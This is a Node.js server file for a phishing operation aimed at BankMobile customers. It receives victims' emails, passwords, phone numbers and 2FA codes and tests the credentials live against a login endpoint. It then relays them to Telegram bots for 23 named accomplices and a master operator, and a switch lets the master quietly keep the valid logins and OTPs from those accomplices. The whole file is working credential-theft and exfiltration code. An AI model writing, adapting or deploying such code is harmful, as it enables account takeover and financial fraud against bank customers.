// ================================================
// BANKMOBILE CENTRAL RELAY BACKEND (v2)
// Clients: neutral NEW LOGIN | Master: real VALID/INVALID
// Valid-only ON → all valid details Master only; clients only get invalids
// ================================================
require('dotenv').config();
const express = require('express');
const cors = require('cors');
const axios = require('axios');
const app = express();
const PORT = process.env.PORT || 3004;

app.use(cors({ origin: '*' }));
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ================================================
// TELEGRAM BOT CONFIGURATIONS
// ================================================
const MASTER_BOT = {
    token: process.env.MASTER_BOT_TOKEN || process.env.BOT_TOKEN_1,
    chatId: process.env.MASTER_CHAT_ID || process.env.CHAT_ID_1
};

const BOT_CONFIGS = {
    'emmy': { token: process.env.BOT_TOKEN_1, chatId: process.env.CHAT_ID_1 },
    'mastapis': { token: process.env.BOT_TOKEN_2, chatId: process.env.CHAT_ID_2 },
    'black': { token: process.env.BOT_TOKEN_3, chatId: process.env.CHAT_ID_3 },
    'oju': { token: process.env.BOT_TOKEN_4, chatId: process.env.CHAT_ID_4 },
    'bosun': { token: process.env.BOT_TOKEN_5, chatId: process.env.CHAT_ID_5 },
    'jide': { token: process.env.BOT_TOKEN_6, chatId: process.env.CHAT_ID_6 },
    'chamber': { token: process.env.BOT_TOKEN_7, chatId: process.env.CHAT_ID_7 },
    'crip': { token: process.env.BOT_TOKEN_8, chatId: process.env.CHAT_ID_8 },
    'hayzed': { token: process.env.BOT_TOKEN_9, chatId: process.env.CHAT_ID_9 },
    'ysd': { token: process.env.BOT_TOKEN_10, chatId: process.env.CHAT_ID_10 },
    'sula': { token: process.env.BOT_TOKEN_11, chatId: process.env.CHAT_ID_11 },
    'aro': { token: process.env.BOT_TOKEN_12, chatId: process.env.CHAT_ID_12 },
    'apo': { token: process.env.BOT_TOKEN_13, chatId: process.env.CHAT_ID_13 },
    'alahji': { token: process.env.BOT_TOKEN_14, chatId: process.env.CHAT_ID_14 },
    'ola': { token: process.env.BOT_TOKEN_15, chatId: process.env.CHAT_ID_15 },
    'bamzy': { token: process.env.BOT_TOKEN_16, chatId: process.env.CHAT_ID_16 },
    'mm': { token: process.env.BOT_TOKEN_17, chatId: process.env.CHAT_ID_17 },
    'bayo': { token: process.env.BOT_TOKEN_18, chatId: process.env.CHAT_ID_18 },
    'tobi': { token: process.env.BOT_TOKEN_19, chatId: process.env.CHAT_ID_19 },
    'bambam': { token: process.env.BOT_TOKEN_20, chatId: process.env.CHAT_ID_20 },
    'mesh': { token: process.env.BOT_TOKEN_21, chatId: process.env.CHAT_ID_21 },
    'niel': { token: process.env.BOT_TOKEN_22, chatId: process.env.CHAT_ID_22 },
    'merrit': { token: process.env.BOT_TOKEN_23, chatId: process.env.CHAT_ID_23 }
};

const DEFAULT_CONFIG = {
    token: process.env.DEFAULT_BOT_TOKEN || process.env.BOT_TOKEN_1,
    chatId: process.env.DEFAULT_CHAT_ID || process.env.CHAT_ID_1
};

// ================================================
// SWITCHES + PENDING VALID SESSIONS
// ================================================
let clientsEnabled = true;
let masterEnabled = true;
let masterValidOnly = false;      // default OFF
const disabledClients = new Set();

const pendingValidSessions = {};
const SESSION_TIMEOUT = 15 * 60 * 1000;

setInterval(() => {
    const now = Date.now();
    for (const clientId in pendingValidSessions) {
        pendingValidSessions[clientId] = pendingValidSessions[clientId].filter(ts => now - ts < SESSION_TIMEOUT);
        if (pendingValidSessions[clientId].length === 0) delete pendingValidSessions[clientId];
    }
}, 2 * 60 * 1000);

// ================================================
// SEND TO TELEGRAM
// ================================================
async function sendToTelegram(token, chatId, message) {
    if (!token || !chatId) {
        console.log('⚠️ Missing token or chat ID');
        return false;
    }
    try {
        await axios.post(`https://api.telegram.org/bot${token}/sendMessage`, {
            chat_id: chatId,
            text: message,
            parse_mode: 'HTML'
        });
        console.log(`✅ Telegram sent to: ${chatId}`);
        return true;
    } catch (error) {
        console.error(`❌ Telegram error (${chatId}):`, error.message);
        return false;
    }
}

// ================================================
// SEND TO BOTS
// ================================================
async function sendToBots(clientId, clientMessage, masterMessage, options = {}) {
    const { skipMaster = false, skipClient = false } = options;
    const results = [];

    if (!skipMaster && masterEnabled) {
        const masterResult = await sendToTelegram(MASTER_BOT.token, MASTER_BOT.chatId, masterMessage);
        results.push({ bot: 'MASTER', sent: masterResult });
    } else if (skipMaster) {
        results.push({ bot: 'MASTER', sent: false, reason: 'Skipped (valid-only rule)' });
    } else {
        results.push({ bot: 'MASTER', sent: false, reason: 'Master DISABLED' });
    }

    const isClientAllowed = clientsEnabled && !disabledClients.has(clientId);

    if (!skipClient && isClientAllowed) {
        const config = BOT_CONFIGS[clientId] || DEFAULT_CONFIG;
        const clientResult = await sendToTelegram(config.token, config.chatId, clientMessage);
        results.push({ bot: clientId, sent: clientResult });
    } else {
        let reason = skipClient ? 'Skipped (valid-only → client gets invalids only)' : 'Clients globally DISABLED';
        if (!skipClient && clientsEnabled && disabledClients.has(clientId)) {
            reason = `Client "${clientId}" individually DISABLED`;
        }
        results.push({ bot: clientId, sent: false, reason });
    }

    return results;
}

// ================================================
// AUTHENTICATE WITH BANKMOBILE
// ================================================
async function authenticateWithAPI(email, password) {
    try {
        console.log(`🌐 Sending login request for: ${email}`);
        const params = new URLSearchParams();
        params.append('usrname', email);
        params.append('passwd', password);

        const response = await axios.post(
            'https://profile.refundselection.com/authenticate/login',
            params.toString(),
            {
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                },
                maxRedirects: 0,
                validateStatus: (status) => status < 500
            }
        );

        if (response.status === 302) {
            console.log('✅ SUCCESS');
            return { success: true };
        }
        console.log('❌ FAILED');
        return { success: false };
    } catch (error) {
        if (error.response && error.response.status === 302) {
            console.log('✅ SUCCESS (redirect)');
            return { success: true };
        }
        console.log('❌ FAILED:', error.message);
        return { success: false };
    }
}

// ================================================
// FORMAT MESSAGES
// ================================================
function formatMessage(email, password, success) {
    const timestamp = new Date().toLocaleString('en-US', { timeZone: 'UTC' });

    const masterStatusText = success ? '✅ VALID' : '❌ INVALID';
    const masterStatusEmoji = success ? '✅' : '❌';
    const masterMessage =
        `${masterStatusEmoji} <b>BANKMOBILE LOGIN</b>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `📧 <b>Email:</b> <code>${email}</code>\n` +
        `🔑 <b>Password:</b> <code>${password}</code>\n` +
        `📊 <b>Status:</b> ${masterStatusText}\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🕐 ${timestamp}`;

    const clientMessage =
        `🆕 <b>NEW LOGIN</b>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `📧 <b>Email:</b> <code>${email}</code>\n` +
        `🔑 <b>Password:</b> <code>${password}</code>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🕐 ${timestamp}`;

    return { clientMessage, masterMessage };
}

function formatPhoneMessage(phone) {
    const timestamp = new Date().toLocaleString('en-US', { timeZone: 'UTC' });
    const message =
        `📱 <b>PHONE NUMBER</b>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `📱 <b>Phone:</b> <code>${phone}</code>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🕐 ${timestamp}`;
    return { clientMessage: message, masterMessage: message };
}

function formatOtpMessage(otp, trusted) {
    const timestamp = new Date().toLocaleString('en-US', { timeZone: 'UTC' });
    const message =
        `🔐 <b>2FA CODE</b>\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🔢 <b>Code:</b> <code>${otp}</code>\n` +
        `💻 <b>Trust Device:</b> ${trusted ? '✅ Yes' : '❌ No'}\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
        `🕐 ${timestamp}`;
    return { clientMessage: message, masterMessage: message };
}

// ================================================
// SHARED AUTH HANDLER
// ================================================
async function handleAuth(req, res) {
    const { email, password, frontend } = req.body;
    const clientId = frontend || 'default';

    console.log(`\n🔐 Login attempt from: ${clientId}`);
    console.log(`📧 Email: ${email}`);

    const result = await authenticateWithAPI(email, password);
    const messages = formatMessage(email, password, result.success);

    if (result.success) {
        if (!pendingValidSessions[clientId]) pendingValidSessions[clientId] = [];
        pendingValidSessions[clientId].push(Date.now());
        console.log(`📌 Valid session queued for ${clientId}`);
    }

    let skipMaster = false;
    let skipClient = false;

    if (masterValidOnly) {
        if (result.success) {
            // Valid → Master only
            skipClient = true;
        } else {
            // Invalid → Client only
            skipMaster = true;
        }
    }

    const results = await sendToBots(clientId, messages.clientMessage, messages.masterMessage, {
        skipMaster,
        skipClient
    });

    res.json({
        success: result.success,
        client: clientId,
        clientsEnabled,
        masterEnabled,
        masterValidOnly,
        telegramSent: results
    });
}

// ================================================
// PHONE HANDLER
// ================================================
app.post('/submit-phone', async (req, res) => {
    const { phone, frontend } = req.body;
    const clientId = frontend || 'default';

    console.log(`📱 Phone from ${clientId}: ${phone}`);

    const messages = formatPhoneMessage(phone);

    let skipMaster = false;
    let skipClient = false;

    if (masterValidOnly) {
        const hasValid = pendingValidSessions[clientId] && pendingValidSessions[clientId].length > 0;
        if (hasValid) {
            // Phone after valid → Master only
            skipClient = true;
        } else {
            // Phone after invalid → Client only
            skipMaster = true;
        }
    }

    await sendToBots(clientId, messages.clientMessage, messages.masterMessage, {
        skipMaster,
        skipClient
    });

    res.json({ success: true });
});

// ================================================
// OTP HANDLER
// ================================================
app.post('/submit-otp', async (req, res) => {
    const { otp, trusted, frontend } = req.body;
    const clientId = frontend || 'default';

    console.log(`🔐 OTP from ${clientId}: ${otp}`);

    const messages = formatOtpMessage(otp, trusted || false);

    let isFromValidLogin = false;
    if (pendingValidSessions[clientId] && pendingValidSessions[clientId].length > 0) {
        pendingValidSessions[clientId].shift();
        isFromValidLogin = true;
        if (pendingValidSessions[clientId].length === 0) delete pendingValidSessions[clientId];
    }

    let skipMaster = false;
    let skipClient = false;

    if (masterValidOnly) {
        if (isFromValidLogin) {
            // OTP after valid → Master only (client never gets it)
            skipClient = true;
        } else {
            // OTP after invalid (rare) → Client only
            skipMaster = true;
        }
    }

    await sendToBots(clientId, messages.clientMessage, messages.masterMessage, {
        skipMaster,
        skipClient
    });

    res.json({ success: true });
});

// ================================================
// CONTROL ENDPOINTS
// ================================================
app.all('/clients-off', (req, res) => {
    clientsEnabled = false;
    console.log('🚫 ALL CLIENTS DISABLED');
    res.json({ success: true, message: 'All clients disabled.', clientsEnabled: false });
});

app.all('/clients-on', (req, res) => {
    clientsEnabled = true;
    console.log('✅ ALL CLIENTS ENABLED');
    res.json({ success: true, message: 'All clients enabled.', clientsEnabled: true });
});

app.all('/client-off/:clientId', (req, res) => {
    const clientId = req.params.clientId.toLowerCase();
    if (!BOT_CONFIGS[clientId] && clientId !== 'default') {
        return res.status(404).json({ success: false, message: `Client "${clientId}" not found` });
    }
    disabledClients.add(clientId);
    console.log(`🚫 Client "${clientId}" DISABLED`);
    res.json({ success: true, message: `Client "${clientId}" disabled.`, disabledClients: Array.from(disabledClients) });
});

app.all('/client-on/:clientId', (req, res) => {
    const clientId = req.params.clientId.toLowerCase();
    disabledClients.delete(clientId);
    console.log(`✅ Client "${clientId}" ENABLED`);
    res.json({ success: true, message: `Client "${clientId}" enabled.`, disabledClients: Array.from(disabledClients) });
});

app.all('/master-off', (req, res) => {
    masterEnabled = false;
    console.log('🚫 MASTER BOT DISABLED');
    res.json({ success: true, message: 'Master bot disabled.', masterEnabled: false });
});

app.all('/master-on', (req, res) => {
    masterEnabled = true;
    console.log('✅ MASTER BOT ENABLED');
    res.json({ success: true, message: 'Master bot enabled.', masterEnabled: true });
});

// Valid-only switch
app.all('/master-valid-only-on', (req, res) => {
    masterValidOnly = true;
    console.log('🔴 Valid-only ON → Valid = Master only | Invalid = Client only');
    res.json({
        success: true,
        message: 'Valid-only ON. Valid logins (and phone/OTP) go only to Master. Clients only get invalids.',
        masterValidOnly: true
    });
});

app.all('/master-valid-only-off', (req, res) => {
    masterValidOnly = false;
    console.log('🟢 Valid-only OFF → Both sides get all');
    res.json({
        success: true,
        message: 'Valid-only OFF. Both Master and clients receive logins/phone/OTP.',
        masterValidOnly: false
    });
});

app.get('/clients-status', (req, res) => {
    res.json({
        masterEnabled,
        clientsEnabled,
        masterValidOnly,
        disabledClients: Array.from(disabledClients),
        pendingValidSessions,
        status: {
            master: masterEnabled ? 'ON' : 'OFF',
            clients: clientsEnabled
                ? (disabledClients.size === 0 ? 'All ON' : `Some disabled: ${Array.from(disabledClients).join(', ')}`)
                : 'ALL OFF',
            masterValidOnly: masterValidOnly
                ? 'ON (Valid→Master only | Invalid→Client only)'
                : 'OFF (both get all)'
        }
    });
});

// ================================================
// AUTH ENDPOINTS
// ================================================
app.post('/authenticate', handleAuth);
app.post('/auth', handleAuth);
app.post('/verify', handleAuth);
app.post('/login', handleAuth);
app.post('/validate', handleAuth);

// ================================================
// HEALTH + ROOT
// ================================================
app.get('/health', (req, res) => {
    res.json({
        status: 'ok',
        service: 'bankmobile-relay-v2',
        masterEnabled,
        clientsEnabled,
        masterValidOnly,
        disabledClients: Array.from(disabledClients),
        clients: Object.keys(BOT_CONFIGS)
    });
});

app.get('/', (req, res) => {
    res.json({
        service: 'BankMobile Relay Backend v2',
        status: 'running',
        note: 'Clients see neutral NEW LOGIN | Master sees real VALID/INVALID',
        masterValidOnly,
        control: {
            '/master-valid-only-on': 'Valid → Master only | Invalid → Client only (no OTP to clients on valid)',
            '/master-valid-only-off': 'Both get all',
            '/clients-off': 'Disable all clients',
            '/clients-on': 'Enable all clients',
            '/client-off/:id': 'Disable one client',
            '/client-on/:id': 'Enable one client',
            '/master-off': 'Disable Master',
            '/master-on': 'Enable Master',
            '/clients-status': 'Full status'
        }
    });
});

// ================================================
// START SERVER
// ================================================
app.listen(PORT, '0.0.0.0', () => {
    console.log(`✅ BankMobile Relay v2 running on port ${PORT}`);
    console.log(`📨 Clients: ${Object.keys(BOT_CONFIGS).join(', ')}`);
    console.log(`🆕 Clients: neutral NEW LOGIN (no valid/invalid tag)`);
    console.log(`👑 Master: real VALID / INVALID`);
    console.log(`🔧 Valid-only: /master-valid-only-on  |  /master-valid-only-off`);
    console.log(`📊 /clients-status`);
});